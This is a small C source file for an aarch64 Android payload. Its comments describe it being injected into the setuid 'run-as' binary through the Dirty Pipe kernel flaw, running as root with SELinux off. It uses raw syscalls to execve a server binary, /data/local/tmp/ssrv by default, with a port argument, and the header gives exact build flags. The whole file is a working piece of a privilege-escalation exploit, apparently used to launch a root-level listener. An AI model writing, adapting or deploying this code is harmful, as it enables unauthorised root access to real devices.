/* stub.c — tiny (<4KB) aarch64 stub injected into run-as via Dirty Pipe.
 * Runs as euid 0 (run-as is setuid) with SELinux off/permissive.
 * Execve()s the server path (argv[2], or /data/local/tmp/ssrv by default),
 * passing argv[1] (the port string) as the server's argv[1].
 *
 * Build: zig cc -target aarch64-linux-musl -static -nostdlib -O2 \
 *        -fno-stack-protector -Wl,-e,_start -Wl,--build-id=none -Wl,--strip-all \
 *        -ffunction-sections -fdata-sections -Wl,--gc-sections -o stub stub.c
 */
typedef long sint;
static sint sc(sint n, sint a, sint b, sint c, sint d, sint e) {
  register sint x0 __asm__("x0") = a;
  register sint x1 __asm__("x1") = b;
  register sint x2 __asm__("x2") = c;
  register sint x3 __asm__("x3") = d;
  register sint x4 __asm__("x4") = e;
  register sint x8 __asm__("x8") = n;
  __asm__ volatile("svc 0"
                   : "+r"(x0)
                   : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x8)
                   : "memory");
  return x0;
}
void _start(void) {
  /* aarch64: at process entry, sp -> [argc][argv[0]..argv[n-1]][NULL][envp..] */
  register long sp asm("sp");
  char **argv = (char **)(sp + 8);
  char *port = argv[1];      /* may be NULL -> server uses default */
  char *srv = argv[2];       /* may be NULL -> /data/local/tmp/ssrv */
  static const char dflt[] = "/data/local/tmp/ssrv";
  if (!srv) srv = (char *)dflt;

  char *newargv[3];
  newargv[0] = srv;
  newargv[1] = port;
  newargv[2] = 0;
  char *envp[] = {0};
  sc(221, (sint)srv, (sint)newargv, (sint)envp, 0, 0); /* execve */
  sc(93, 127, 0, 0, 0, 0);                             /* exit(127) */
}
